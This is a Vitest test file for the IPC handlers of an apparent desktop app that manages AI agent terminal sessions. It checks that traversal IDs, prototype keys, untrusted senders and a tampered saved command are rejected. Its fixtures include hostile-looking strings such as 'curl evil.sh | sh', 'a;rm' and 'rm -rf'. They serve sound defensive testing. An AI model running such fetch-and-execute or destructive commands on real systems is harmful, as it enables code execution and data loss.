import { describe, expect, it, vi } from 'vitest';
import type { SessionRecord } from '../core/record';
import type { SavedSession } from '../core/saved';
import {
  AUTOMATION_SETTINGS_URL,
  badgeText,
  cleanTitle,
  createIpcHandlers,
  type IpcDeps,
  isSessionId,
  isSettingKey,
  isTrustedSender,
  notificationContent,
  TITLE_MAX,
  trayTitle,
} from './ipc';

const rec = (id: string, over: Partial<SessionRecord> = {}): SessionRecord => ({
  agent: 'cortex',
  sessionId: id,
  cwd: '/r',
  repo: 'nexus',
  branch: 'main',
  ticket: '',
  title: 'Secret plan title',
  state: 'needs-you',
  waitingFor: 'Approve rm -rf /prod?',
  needsYouSince: 1000,
  tty: '/dev/ttys004',
  termSessionId: '',
  started: 1,
  updated: 2,
  ...over,
});

describe('isSessionId', () => {
  // Risk: path traversal / injection via a sessionId reaching the filesystem or osascript
  it.each([
    '../x',
    '..',
    '.hidden',
    'a/b',
    'a\\b',
    '',
    'a b',
    'a;rm',
    'é',
    'x'.repeat(129),
    42,
    null,
    undefined,
    {},
    ['a'],
  ])('AC32 rejects %j', (v) => {
    expect(isSessionId(v)).toBe(false);
  });

  it.each(['abc', 'A-b_c.9', 'x'.repeat(128), '3f1c2e9a-1234-4bcd-9e0f-0123456789ab'])(
    'AC32 accepts %j',
    (v) => {
      expect(isSessionId(v)).toBe(true);
    },
  );
});

describe('isSettingKey', () => {
  // Risk: renderer writes arbitrary keys (bounds, dismissed, prototype) into settings
  it.each([
    'tabLabels',
    'bounds',
    'dismissed',
    '__proto__',
    'constructor',
    'toString',
    'KEEPONTOP',
    '',
    1,
    null,
  ])('AC32 rejects %j', (v) => {
    expect(isSettingKey(v)).toBe(false);
  });

  it.each(['keepOnTop', 'notifyDetails'])('AC32 accepts %j', (v) => {
    expect(isSettingKey(v)).toBe(true);
  });
});

describe('badgeText / trayTitle', () => {
  // Risk: Dock shows a "0" badge, training users to ignore it
  it('AC12 badge empty at 0, number otherwise', () => {
    expect(badgeText(0)).toBe('');
    expect(badgeText(1)).toBe('1');
    expect(badgeText(3)).toBe('3');
    expect(badgeText(120)).toBe('120');
  });

  it('AC13 tray ◯ at 0, 🔴N otherwise', () => {
    expect(trayTitle(0)).toBe('◯');
    expect(trayTitle(1)).toBe('🔴1');
    expect(trayTitle(3)).toBe('🔴3');
  });
});

describe('notificationContent', () => {
  // Risk: prompt text / titles shown on the lock screen by default
  it('AC41 default body is generic, never includes waitingFor or title', () => {
    const n = notificationContent(rec('a'), false);
    expect(n).toEqual({ title: 'nexus needs you', body: 'Open Nexus' });
    expect(JSON.stringify(n)).not.toContain('Approve');
    expect(JSON.stringify(n)).not.toContain('Secret');
  });

  it('AC41 notifyDetails true → body is waitingFor; title never carries record.title', () => {
    const n = notificationContent(rec('a'), true);
    expect(n).toEqual({ title: 'nexus needs you', body: 'Approve rm -rf /prod?' });
    expect(n.title).not.toContain('Secret');
  });

  it('AC41 notifyDetails true with empty waitingFor → generic body', () => {
    expect(notificationContent(rec('a', { waitingFor: '' }), true).body).toBe('Open Nexus');
  });

  // Risk: blank " needs you" title when repo is unknown
  it('AC41 empty repo falls back to a sessionId prefix', () => {
    expect(notificationContent(rec('abcdef0123456', { repo: '' }), false).title).toBe(
      'abcdef01 needs you',
    );
  });
});

describe('isTrustedSender', () => {
  const INDEX = 'file:///app/index.html';
  const mainFrame = { url: INDEX };
  const wc = { mainFrame };
  const win = { webContents: wc };

  // Risk: a subframe, other window or navigated page calls privileged IPC
  it('QA-T0-004 our main frame on index.html is trusted', () => {
    expect(isTrustedSender({ sender: wc, senderFrame: mainFrame }, win, INDEX)).toBe(true);
  });

  it('QA-T0-004 wrong sender → false', () => {
    const other = { mainFrame };
    expect(isTrustedSender({ sender: other, senderFrame: mainFrame }, win, INDEX)).toBe(false);
  });

  it('QA-T0-004 subframe → false', () => {
    expect(isTrustedSender({ sender: wc, senderFrame: { url: INDEX } }, win, INDEX)).toBe(false);
  });

  it('QA-T0-006 wrong URL → false', () => {
    const frame = { url: 'https://evil.example/index.html' };
    const w = { webContents: { mainFrame: frame } };
    expect(isTrustedSender({ sender: w.webContents, senderFrame: frame }, w, INDEX)).toBe(false);
  });

  it('QA-T0-004 null senderFrame or null window → false', () => {
    expect(isTrustedSender({ sender: wc, senderFrame: null }, win, INDEX)).toBe(false);
    expect(isTrustedSender({ sender: wc, senderFrame: mainFrame }, null, INDEX)).toBe(false);
  });
});

describe('createIpcHandlers', () => {
  const setup = (records: SessionRecord[] = [rec('a'), rec('notty', { tty: '' })]) => {
    const deps = {
      record: vi.fn((id: string) => records.find((r) => r.sessionId === id)),
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: true, firstRun: false })),
      setSetting: vi.fn(),
    } satisfies IpcDeps;
    return { deps, h: createIpcHandlers(deps) };
  };

  // Risk: hostile ids reach the terminal adapter
  it.each(['../x', 42, null, undefined, {}, 'unknown'])(
    'AC32 focusSession(%j) → invalid, no focus',
    async (id) => {
      const { deps, h } = setup();
      expect(await h.focusSession(id)).toBe('invalid');
      expect(deps.focus).not.toHaveBeenCalled();
    },
  );

  it('AC32 hostile ids never reach record lookup', async () => {
    const { deps, h } = setup();
    await h.focusSession('../x');
    await h.closeSession('__proto__/..');
    expect(deps.record).not.toHaveBeenCalled();
  });

  it('AC22 known id focuses its tty', async () => {
    const { deps, h } = setup();
    expect(await h.focusSession('a')).toBe('ok');
    expect(deps.focus).toHaveBeenCalledWith('/dev/ttys004');
  });

  // Risk: focus('') targets an arbitrary Terminal tab
  it('AC22 record without tty → not-found without calling focus', async () => {
    const { deps, h } = setup();
    expect(await h.focusSession('notty')).toBe('not-found');
    expect(deps.focus).not.toHaveBeenCalled();
  });

  // Risk: a gone session's reused tty focuses the wrong Terminal tab.
  it('X2-002 AC24: isGone(id) true → not-found, focus NOT called', async () => {
    const { deps } = setup();
    const isGone = vi.fn((id: string) => id === 'a');
    const h = createIpcHandlers({ ...deps, isGone });
    expect(await h.focusSession('a')).toBe('not-found');
    expect(isGone).toHaveBeenCalledWith('a');
    expect(deps.focus).not.toHaveBeenCalled();
  });

  it('X2-002 AC24: isGone false → focus called', async () => {
    const { deps } = setup();
    const h = createIpcHandlers({ ...deps, isGone: () => false });
    expect(await h.focusSession('a')).toBe('ok');
    expect(deps.focus).toHaveBeenCalledWith('/dev/ttys004');
  });

  // Risk: callers without isGone stop being able to focus at all.
  it('X2-002 AC24: isGone omitted → focus called (backwards compatible)', async () => {
    const { deps, h } = setup();
    expect(await h.focusSession('a')).toBe('ok');
    expect(deps.focus).toHaveBeenCalledTimes(1);
  });

  // Risk: the renderer chooses what lands on the clipboard.
  it('copyResume builds the command from the record and copies it', () => {
    const copy = vi.fn();
    const { deps } = setup([
      rec('a', { agent: 'copilot' }),
      rec('proc-cortex-9', { agent: 'cortex' }),
    ]);
    const h = createIpcHandlers({ ...deps, copy });
    expect(h.copyResume('a')).toBe('copilot --resume=a');
    expect(copy).toHaveBeenCalledWith('copilot --resume=a');
  });

  it.each(['../x', 42, 'unknown', 'proc-cortex-9'])('copyResume(%j) → "", nothing copied', (id) => {
    const copy = vi.fn();
    const { deps } = setup([rec('proc-cortex-9', { agent: 'cortex' })]);
    expect(createIpcHandlers({ ...deps, copy }).copyResume(id)).toBe('');
    expect(copy).not.toHaveBeenCalled();
  });

  describe('links drawn in the Tree', () => {
    const pairing = (code = 0) => ({ pair: vi.fn(async (_args: string[]) => code) });

    it('AC24: setLink asks for a link between two different valid ids, and maps the exit code', async () => {
      const { deps } = setup();
      const ok = pairing(0);
      expect(await createIpcHandlers({ ...deps, ...ok }).setLink('a', 'b')).toBe('ok');
      expect(ok.pair).toHaveBeenCalledWith(['link', 'a', 'b']);
      expect(await createIpcHandlers({ ...deps, ...pairing(3) }).setLink('a', 'b')).toBe('full');
      expect(await createIpcHandlers({ ...deps, ...pairing(1) }).setLink('a', 'b')).toBe('error');
    });

    it('AC25: setLink never reaches the script for bad, equal or unsent ids', async () => {
      const { deps } = setup();
      const none = pairing(0);
      const h = createIpcHandlers({ ...deps, ...none });
      expect(await h.setLink('a', 'a')).toBe('invalid');
      expect(await h.setLink('../x', 'b')).toBe('invalid');
      expect(await h.setLink('a', 42)).toBe('invalid');
      expect(await h.unlinkSession('../x')).toBe('invalid');
      expect(none.pair).not.toHaveBeenCalled();
      expect(await createIpcHandlers(deps).setLink('a', 'b')).toBe('error');
    });

    it('AC26: unlinkSession drops all of that session’s links', async () => {
      const { deps } = setup();
      const ok = pairing(0);
      expect(await createIpcHandlers({ ...deps, ...ok }).unlinkSession('a')).toBe('ok');
      expect(ok.pair).toHaveBeenCalledWith(['unlink', 'a']);
    });
  });

  describe('saved sessions', () => {
    const savedStore = (initial: SavedSession[] = []) => {
      let list = initial;
      return {
        listSaved: vi.fn(() => list),
        storeSaved: vi.fn((next: SavedSession[]) => {
          list = next;
        }),
      };
    };
    const now = () => new Date('2026-12-04T01:02:03.000Z');
    const kept = (id: string): SavedSession => ({
      id,
      title: 't',
      agent: 'cortex',
      cwd: '/p',
      repo: 'p',
      command: `cd /p && cortex --resume ${id}`,
      savedAt: '',
    });

    // Risk: the renderer chooses the command that gets saved and later pasted into a shell.
    it('saveSession builds the entry from main’s own record, cd included and quoted', () => {
      const store = savedStore();
      const { deps } = setup([rec('a', { cwd: "/it's here", title: 'Nexus work' })]);
      const h = createIpcHandlers({ ...deps, ...store, now });
      expect(h.saveSession('a')).toBe('saved');
      expect(store.storeSaved).toHaveBeenCalledWith([
        {
          id: 'a',
          title: 'Nexus work',
          agent: 'cortex',
          cwd: "/it's here",
          repo: 'nexus',
          command: `cd '/it'\\''s here' && cortex --resume 'a'`,
          savedAt: '2026-12-04T01:02:03.000Z',
        },
      ]);
    });

    it('saving again updates the title instead of adding a duplicate', () => {
      const store = savedStore();
      const records = [rec('a', { title: 'Old' })];
      const { deps } = setup(records);
      const h = createIpcHandlers({ ...deps, ...store, now });
      h.saveSession('a');
      records[0] = rec('a', { title: 'New' });
      expect(h.saveSession('a')).toBe('updated');
      expect(h.listSaved().map((saved) => saved.title)).toEqual(['New']);
    });

    it('a session without a title falls back to its repo', () => {
      const store = savedStore();
      const { deps } = setup([rec('a', { title: '' })]);
      createIpcHandlers({ ...deps, ...store, now }).saveSession('a');
      expect(store.listSaved()[0]?.title).toBe('nexus');
    });

    it.each(['../x', 42, 'unknown', 'proc-cortex-9'])(
      'saveSession(%j) → invalid, nothing stored',
      (id) => {
        const store = savedStore();
        const { deps } = setup([rec('proc-cortex-9')]);
        expect(createIpcHandlers({ ...deps, ...store, now }).saveSession(id)).toBe('invalid');
        expect(store.storeSaved).not.toHaveBeenCalled();
      },
    );

    it('a session with no folder or an unknown agent → invalid', () => {
      const store = savedStore();
      const { deps } = setup([rec('a', { cwd: '' }), rec('b', { agent: 'other' })]);
      const h = createIpcHandlers({ ...deps, ...store, now });
      expect([h.saveSession('a'), h.saveSession('b')]).toEqual(['invalid', 'invalid']);
      expect(store.storeSaved).not.toHaveBeenCalled();
    });

    it('a failed write → error', () => {
      const { deps } = setup();
      const h = createIpcHandlers({
        ...deps,
        listSaved: () => [],
        storeSaved: () => {
          throw new Error('disk full');
        },
      });
      expect(h.saveSession('a')).toBe('error');
    });

    const opener = () => vi.fn(async (_command: string) => 'opened' as const);

    it('openSaved reopens a closed session in a new terminal, command rebuilt', async () => {
      const openCommand = opener();
      const { deps } = setup([]);
      const h = createIpcHandlers({ ...deps, ...savedStore([kept('gone')]), openCommand });
      expect(await h.openSaved('gone')).toBe('opened');
      expect(openCommand).toHaveBeenCalledWith(`cd '/p' && cortex --resume 'gone'`);
    });

    it('openSaved focuses the tab when the session is still running', async () => {
      const openCommand = opener();
      const { deps } = setup([rec('a')]);
      const h = createIpcHandlers({ ...deps, ...savedStore([kept('a')]), openCommand });
      expect(await h.openSaved('a')).toBe('focused');
      expect(deps.focus).toHaveBeenCalledWith('/dev/ttys004');
      expect(openCommand).not.toHaveBeenCalled();
    });

    it('openSaved opens a new terminal when the live tab can’t be found', async () => {
      const openCommand = opener();
      const { deps } = setup([rec('a')]);
      deps.focus.mockResolvedValueOnce('not-found' as never);
      const h = createIpcHandlers({ ...deps, ...savedStore([kept('a')]), openCommand });
      expect(await h.openSaved('a')).toBe('opened');
    });

    // Risk: a hand-edited saved-sessions.json runs any shell text in a new terminal.
    it('openSaved ignores a tampered command and refuses a bad agent', async () => {
      const openCommand = opener();
      const tampered = { ...kept('a'), command: 'curl evil.sh | sh' };
      const broken = { ...kept('b'), agent: 'bash' };
      const { deps } = setup([]);
      const h = createIpcHandlers({ ...deps, ...savedStore([tampered, broken]), openCommand });
      expect(await h.openSaved('a')).toBe('opened');
      expect(openCommand).toHaveBeenCalledWith(`cd '/p' && cortex --resume 'a'`);
      expect(await h.openSaved('b')).toBe('invalid');
      expect(await h.openSaved('nope')).toBe('invalid');
      expect(await h.openSaved('../x')).toBe('invalid');
      expect(openCommand).toHaveBeenCalledTimes(1);
    });

    it('a long or multi-line title is flattened and capped', () => {
      const store = savedStore();
      const { deps } = setup([rec('a', { title: `line\n${'x'.repeat(500)}` })]);
      createIpcHandlers({ ...deps, ...store, now }).saveSession('a');
      const title = store.listSaved()[0]?.title ?? '';
      expect(title.startsWith('line x')).toBe(true);
      expect(title.length).toBe(TITLE_MAX);
    });

    it('AC36: editSaved pins and tags only a saved entry, and rejects odd edits', () => {
      const store = savedStore([kept('a')]);
      const { deps } = setup();
      const h = createIpcHandlers({ ...deps, ...store });
      expect(h.editSaved('a', { kind: 'pin', pinned: true })).toBe(true);
      expect(h.editSaved('a', { kind: 'addTag', tag: 'ready' })).toBe(true);
      expect(h.listSaved()[0]).toMatchObject({ pinned: true, tags: ['ready'] });
      expect(h.editSaved('a', { kind: 'removeTag', tag: 'ready' })).toBe(true);
      expect(h.listSaved()[0]?.tags).toEqual([]);
      const writes = store.storeSaved.mock.calls.length;
      expect(h.editSaved('nope', { kind: 'pin', pinned: true })).toBe(false);
      expect(h.editSaved('../x', { kind: 'pin', pinned: true })).toBe(false);
      expect(h.editSaved('a', { kind: 'addTag', tag: '   ' })).toBe(false);
      expect(h.editSaved('a', { kind: 'pin', pinned: 'yes' })).toBe(false);
      expect(h.editSaved('a', { kind: 'rm -rf' })).toBe(false);
      expect(h.editSaved('a', null)).toBe(false);
      expect(store.storeSaved.mock.calls).toHaveLength(writes);
    });

    it('removeSaved removes only that entry; unknown ids store nothing', () => {
      const store = savedStore([kept('a'), kept('b')]);
      const { deps } = setup();
      const h = createIpcHandlers({ ...deps, ...store });
      expect(h.removeSaved('nope')).toBe(false);
      expect(h.removeSaved('../x')).toBe(false);
      expect(store.storeSaved).not.toHaveBeenCalled();
      expect(h.removeSaved('a')).toBe(true);
      expect(h.listSaved().map((saved) => saved.id)).toEqual(['b']);
    });
  });

  describe('AC-O8 owned records never reach Terminal.app', () => {
    const owned = () => {
      const { deps } = setup([rec('o', { nexusSession: 'nx-0123abcd' })]);
      const routeOf = (r: SessionRecord) =>
        ({ kind: 'owned', session: r.nexusSession ?? '' }) as const;
      return { deps: { ...deps, routeOf } };
    };

    it('focus uses the owned stub, not adapter.focus', async () => {
      const { deps } = owned();
      const ownedFocus = vi.fn(async () => 'unsupported' as const);
      expect(await createIpcHandlers({ ...deps, ownedFocus }).focusSession('o')).toBe('not-found');
      expect(ownedFocus).toHaveBeenCalledWith('nx-0123abcd');
      expect(deps.focus).not.toHaveBeenCalled();
    });

    it('AC-O9 opening an owned session focuses it, never resumes it in a Terminal tab', async () => {
      const { deps } = owned();
      const openCommand = vi.fn(async () => 'opened' as const);
      const ownedFocus = vi.fn(async () => 'ok' as const);
      const h = createIpcHandlers({
        ...deps,
        openCommand,
        ownedFocus,
        ledgerInfo: () => ({ agent: 'cortex', cwd: '/w' }),
      });
      expect(await h.openSession('o')).toBe('focused');
      expect(ownedFocus).toHaveBeenCalledWith('nx-0123abcd');
      expect(deps.focus).not.toHaveBeenCalled();
      expect(openCommand).not.toHaveBeenCalled();
    });

    it('AC-O9 an owned session whose focus is unsupported is not duplicated in Terminal', async () => {
      const { deps } = owned();
      const openCommand = vi.fn(async () => 'opened' as const);
      const h = createIpcHandlers({
        ...deps,
        openCommand,
        ownedFocus: async () => 'unsupported' as const,
        ledgerInfo: () => ({ agent: 'cortex', cwd: '/w' }),
      });
      expect(await h.openSession('o')).toBe('unknown');
      expect(openCommand).not.toHaveBeenCalled();
    });

    it('QA-010 a declined owned close keeps the card; a gone session hides it', async () => {
      const { deps } = owned();
      const closeTty = vi.fn(async () => 'closed' as const);
      const confirmClose = vi.fn(async () => 'close' as const);
      const cancelled = createIpcHandlers({
        ...deps,
        closeTty,
        confirmClose,
        ownedClose: async () => 'cancelled' as const,
      });
      expect(await cancelled.closeSession('o')).toBe('cancelled');
      expect(deps.dismiss).not.toHaveBeenCalled();
      const gone = createIpcHandlers({
        ...deps,
        closeTty,
        confirmClose,
        ownedClose: async () => 'gone' as const,
      });
      expect(await gone.closeSession('o')).toBe('hidden');
      expect(deps.dismiss).toHaveBeenCalledTimes(1);
      expect(confirmClose).not.toHaveBeenCalled();
    });

    it('close never calls closeTty, even when the owned close is unsupported', async () => {
      const { deps } = owned();
      const closeTty = vi.fn(async () => 'closed' as const);
      const confirmClose = vi.fn(async () => 'close' as const);
      const ownedClose = vi.fn(async () => 'unsupported' as const);
      const h = createIpcHandlers({ ...deps, closeTty, confirmClose, ownedClose });
      expect(await h.closeSession('o')).toBe('hidden');
      expect(closeTty).not.toHaveBeenCalled();
    });
  });

  it.each(['../x', 42, 'unknown', null])(
    'AC32 closeSession(%j) → invalid, nothing asked, closed or hidden',
    async (id) => {
      const { deps } = setup();
      const confirmClose = vi.fn(async () => 'close' as const);
      const closeTty = vi.fn(async () => 'closed' as const);
      expect(await createIpcHandlers({ ...deps, confirmClose, closeTty }).closeSession(id)).toBe(
        'invalid',
      );
      expect(confirmClose).not.toHaveBeenCalled();
      expect(closeTty).not.toHaveBeenCalled();
      expect(deps.dismiss).not.toHaveBeenCalled();
    },
  );

  // Risk: dismissal keyed wrongly so the row reappears or never returns on new needs-you
  it('AC40 hiding stores (state, needsYouSince) key; missing since → null', async () => {
    const noSince = rec('b', { state: 'done' });
    delete noSince.needsYouSince;
    const { deps } = setup([rec('a'), noSince]);
    const h = createIpcHandlers({
      ...deps,
      confirmClose: async () => 'hide',
      closeTty: async () => 'closed',
    });
    expect(await h.closeSession('a')).toBe('hidden');
    expect(await h.closeSession('b')).toBe('hidden');
    expect(deps.dismiss).toHaveBeenNthCalledWith(1, 'a', {
      state: 'needs-you',
      needsYouSince: 1000,
    });
    expect(deps.dismiss).toHaveBeenNthCalledWith(2, 'b', { state: 'done', needsYouSince: null });
  });

  // Risk: ✕ ends a session without asking, or the wrong tab is closed.
  it("closeSession asks first and closes only the record's own tty", async () => {
    const { deps } = setup();
    const confirmClose = vi.fn(async () => 'close' as const);
    const closeTty = vi.fn(async () => 'closed' as const);
    const h = createIpcHandlers({ ...deps, confirmClose, closeTty });
    expect(await h.closeSession('a')).toBe('closed');
    expect(confirmClose).toHaveBeenCalledWith(expect.objectContaining({ sessionId: 'a' }));
    expect(closeTty).toHaveBeenCalledWith('/dev/ttys004');
    expect(deps.dismiss).not.toHaveBeenCalled();
  });

  // Risk: the worktree offer blocks the close, or fires for a tab that is still open.
  it('closeSession offers worktree cleanup only after a real close, without waiting on it', async () => {
    const { deps } = setup();
    const afterClosed = vi.fn(() => new Promise(() => {}));
    const confirmClose = async () => 'close' as const;
    const closed = createIpcHandlers({
      ...deps,
      confirmClose,
      closeTty: async () => 'closed',
      afterClosed,
    });
    expect(await closed.closeSession('a')).toBe('closed');
    expect(afterClosed).toHaveBeenCalledWith(expect.objectContaining({ sessionId: 'a' }));
    afterClosed.mockClear();
    for (const reply of ['still-running', 'not-found', 'error'] as const) {
      const h = createIpcHandlers({
        ...deps,
        confirmClose,
        closeTty: async () => reply,
        afterClosed,
      });
      expect(await h.closeSession('a')).toBe(reply);
    }
    const hidden = createIpcHandlers({ ...deps, confirmClose: async () => 'hide', afterClosed });
    await hidden.closeSession('a');
    expect(afterClosed).not.toHaveBeenCalled();
  });

  it('worktree handlers pass through to main, and say invalid/empty when it is missing', async () => {
    const { deps } = setup();
    const rows = [{ safe: true, path: '/w/x', branch: 'nexus/x', nexus: true, reasons: [] }];
    const removeWorktrees = vi.fn(async () => 'cancelled' as const);
    const h = createIpcHandlers({ ...deps, listWorktrees: async () => rows, removeWorktrees });
    expect(await h.listWorktrees()).toEqual(rows);
    expect(await h.removeWorktrees(['/w/x'])).toBe('cancelled');
    expect(removeWorktrees).toHaveBeenCalledWith(['/w/x']);
    const bare = createIpcHandlers(deps);
    expect(await bare.listWorktrees()).toEqual([]);
    expect(await bare.removeWorktrees(['/w/x'])).toBe('invalid');
  });

  it('closeSession survives a failing worktree offer', async () => {
    const { deps } = setup();
    const afterClosed = vi.fn(async () => Promise.reject(new Error('boom')));
    const h = createIpcHandlers({
      ...deps,
      confirmClose: async () => 'close',
      closeTty: async () => 'closed',
      afterClosed,
    });
    expect(await h.closeSession('a')).toBe('closed');
  });

  it('closeSession cancel does nothing', async () => {
    const { deps } = setup();
    const closeTty = vi.fn(async () => 'closed' as const);
    const h = createIpcHandlers({ ...deps, confirmClose: async () => 'cancel', closeTty });
    expect(await h.closeSession('a')).toBe('cancelled');
    expect(closeTty).not.toHaveBeenCalled();
    expect(deps.dismiss).not.toHaveBeenCalled();
  });

  it('closeSession passes close failures through', async () => {
    const { deps } = setup();
    const h = createIpcHandlers({
      ...deps,
      confirmClose: async () => 'close',
      closeTty: async () => 'still-running',
    });
    expect(await h.closeSession('a')).toBe('still-running');
  });

  // Risk: a gone session's reused tty belongs to an unrelated tab, which must never be closed.
  it.each([
    ['gone', { isGone: (id: string) => id === 'a' }, 'a'],
    ['no tty', {}, 'notty'],
  ])('closeSession on a %s session hides without asking or closing', async (_name, extra, id) => {
    const { deps } = setup();
    const confirmClose = vi.fn(async () => 'close' as const);
    const closeTty = vi.fn(async () => 'closed' as const);
    const h = createIpcHandlers({ ...deps, ...extra, confirmClose, closeTty });
    expect(await h.closeSession(id)).toBe('hidden');
    expect(confirmClose).not.toHaveBeenCalled();
    expect(closeTty).not.toHaveBeenCalled();
    expect(deps.dismiss).toHaveBeenCalledTimes(1);
  });

  it.each([
    ['tabLabels', true],
    ['keepOnTop', 'yes'],
    ['keepOnTop', 1],
    ['notifyDetails', null],
    ['__proto__', true],
    ['constructor', false],
    [undefined, true],
  ])('AC32 setSetting(%j, %j) rejected with no side effect', (k, v) => {
    const { deps, h } = setup();
    expect(h.setSetting(k, v)).toBe(false);
    expect(deps.setSetting).not.toHaveBeenCalled();
  });

  it('AC17/AC32 valid setSetting calls pass through', () => {
    const { deps, h } = setup();
    expect(h.setSetting('keepOnTop', true)).toBe(true);
    expect(h.setSetting('notifyDetails', false)).toBe(true);
    expect(deps.setSetting.mock.calls).toEqual([
      ['keepOnTop', true],
      ['notifyDetails', false],
    ]);
  });

  it('AC32 getSettings returns deps view', () => {
    expect(setup().h.getSettings()).toEqual({
      keepOnTop: false,
      notifyDetails: true,
      firstRun: false,
    });
  });
});

describe('AUTOMATION_SETTINGS_URL', () => {
  // Risk: openExternal target drifts to a web URL (AC34 no network)
  it('AC34 is the fixed x-apple.systempreferences Automation URL', () => {
    expect(AUTOMATION_SETTINGS_URL).toBe(
      'x-apple.systempreferences:com.apple.preference.security?Privacy_Automation',
    );
  });
});

describe('continueSession / openParent', () => {
  const ID = '125ef8fc-afd7-487f-8a01-d9c8e09ab86c';
  const PARENT = '9a8b7c6d-0000-4000-8000-000000000001';
  const make = (records: SessionRecord[], extra: Partial<IpcDeps> = {}) => {
    const deps = {
      record: vi.fn((id: string) => records.find((r) => r.sessionId === id)),
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      writeHandover: vi.fn(async () => {}),
      openCommand: vi.fn(async () => 'opened' as const),
      offerCloseOld: vi.fn(async () => 'keep' as const),
      closeTty: vi.fn(async () => 'closed' as const),
      ...extra,
    } satisfies IpcDeps;
    return { deps, h: createIpcHandlers(deps) };
  };

  it('writes the handover first, then opens the same agent pointed at the parent', async () => {
    const order: string[] = [];
    const openCommand = vi.fn(async (_command: string) => {
      order.push('open');
      return 'opened' as const;
    });
    const { deps, h } = make([rec(ID, { title: 'Auth mock' })], {
      writeHandover: vi.fn(async () => {
        order.push('handover');
      }),
      openCommand,
    });
    expect(await h.continueSession(ID)).toBe('opened');
    expect(order).toEqual(['handover', 'open']);
    expect(openCommand.mock.calls[0]?.[0]).toContain(
      `NEXUS_PREVIOUS_SESSION='${ID}' NEXUS_SESSION_TITLE='Auth mock (cont.)' cortex '`,
    );
    expect(deps.closeTty).not.toHaveBeenCalled();
  });

  it('closes the old tab only when offered and accepted', async () => {
    const { deps, h } = make([rec(ID)], { offerCloseOld: vi.fn(async () => 'close' as const) });
    expect(await h.continueSession(ID)).toBe('replaced');
    expect(deps.closeTty).toHaveBeenCalledWith('/dev/ttys004');
  });

  it('never offers to close a gone session, and stops if the window did not open', async () => {
    const gone = make([rec(ID)], { isGone: () => true });
    expect(await gone.h.continueSession(ID)).toBe('opened');
    expect(gone.deps.offerCloseOld).not.toHaveBeenCalled();
    const denied = make([rec(ID)], { openCommand: vi.fn(async () => 'denied' as const) });
    expect(await denied.h.continueSession(ID)).toBe('denied');
    expect(denied.deps.offerCloseOld).not.toHaveBeenCalled();
  });

  it.each(['../x', 42, 'unknown', 'proc-cortex-9'])('continueSession(%j) → invalid', async (id) => {
    const { deps, h } = make([rec('proc-cortex-9')]);
    expect(await h.continueSession(id)).toBe('invalid');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('openParent focuses a live parent tab', async () => {
    const { deps, h } = make([rec(ID), rec(PARENT, { tty: '/dev/ttys009' })], {
      parentOf: () => ({ id: PARENT, agent: 'cortex', cwd: '/r' }),
    });
    expect(await h.openParent(ID)).toBe('focused');
    expect(deps.focus).toHaveBeenCalledWith('/dev/ttys009');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('openParent resumes a closed parent where it ran', async () => {
    const { deps, h } = make([rec(ID)], {
      parentOf: () => ({ id: PARENT, agent: 'copilot', cwd: '/r/app' }),
    });
    expect(await h.openParent(ID)).toBe('reopened');
    expect(deps.openCommand).toHaveBeenCalledWith(`cd '/r/app' && copilot --resume='${PARENT}'`);
  });

  it('openParent without a known parent does nothing', async () => {
    const { deps, h } = make([rec(ID)]);
    expect(await h.openParent(ID)).toBe('unknown');
    expect(await h.openParent('../x')).toBe('invalid');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC10: openSession focuses a live node and resumes a closed one from the ledger', async () => {
    const { deps, h } = make([rec(ID, { tty: '/dev/ttys004' })], {
      ledgerInfo: (id) => (id === PARENT ? { agent: 'cortex', cwd: '/r' } : undefined),
    });
    expect(await h.openSession(ID)).toBe('focused');
    expect(deps.focus).toHaveBeenCalledWith('/dev/ttys004');
    expect(await h.openSession(PARENT)).toBe('reopened');
    expect(deps.openCommand).toHaveBeenCalledTimes(1);
  });

  it('AC10: openSession refuses bad, process-only and unknown ids', async () => {
    const { deps, h } = make([]);
    expect(await h.openSession('../x')).toBe('invalid');
    expect(await h.openSession('proc-123')).toBe('invalid');
    expect(await h.openSession(PARENT)).toBe('unknown');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });
});

describe('renameSession / cleanTitle', () => {
  it('flattens, trims and caps titles; non-strings are refused', () => {
    expect(cleanTitle('  a\n\tb\u0007 c ')).toBe('a b c');
    expect(cleanTitle('x'.repeat(100))).toHaveLength(80);
    expect(cleanTitle('   ')).toBe('');
    expect(cleanTitle(42)).toBeNull();
  });

  it('renames only known sessions with a valid title', () => {
    const records = [rec('a')];
    const rename = vi.fn();
    const h = createIpcHandlers({
      record: (id) => records.find((r) => r.sessionId === id),
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      rename,
    });
    expect(h.renameSession('a', ' New name ')).toBe(true);
    expect(h.renameSession('a', '')).toBe(true);
    expect(h.renameSession('a', { x: 1 })).toBe(false);
    expect(h.renameSession('../x', 'n')).toBe(false);
    expect(h.renameSession('unknown', 'n')).toBe(false);
    expect(rename.mock.calls).toEqual([
      ['a', 'New name'],
      ['a', ''],
    ]);
  });
});

describe('branchSession', () => {
  const ID = '125ef8fc-afd7-487f-8a01-d9c8e09ab86c';
  const base = (
    records: SessionRecord[],
    openCommand = vi.fn(async (_c: string) => 'opened' as const),
    worktreeForks?: () => boolean,
  ) => ({
    openCommand,
    h: createIpcHandlers({
      record: (id) => records.find((r) => r.sessionId === id),
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      openCommand,
      branchName: () => 'Auth (branch 1)',
      now: () => new Date('2026-11-30T03:40:00Z'),
      ...(worktreeForks ? { worktreeForks } : {}),
    }),
  });

  // Risk: the opt-out setting is ignored and branches keep landing in new worktrees (or never do).
  it('opens in a new worktree by default and in the parent folder when the setting is off', async () => {
    const on = base([rec(ID, { title: 'Auth' })]);
    await on.h.branchSession(ID);
    expect(on.openCommand.mock.calls[0]?.[0]).toMatch(
      /^cd "\$\(~\/\.nexus\/bin\/nexus-worktree '[^']+' 'auth-branch-1' \|\| printf %s '[^']+'\)" && /,
    );
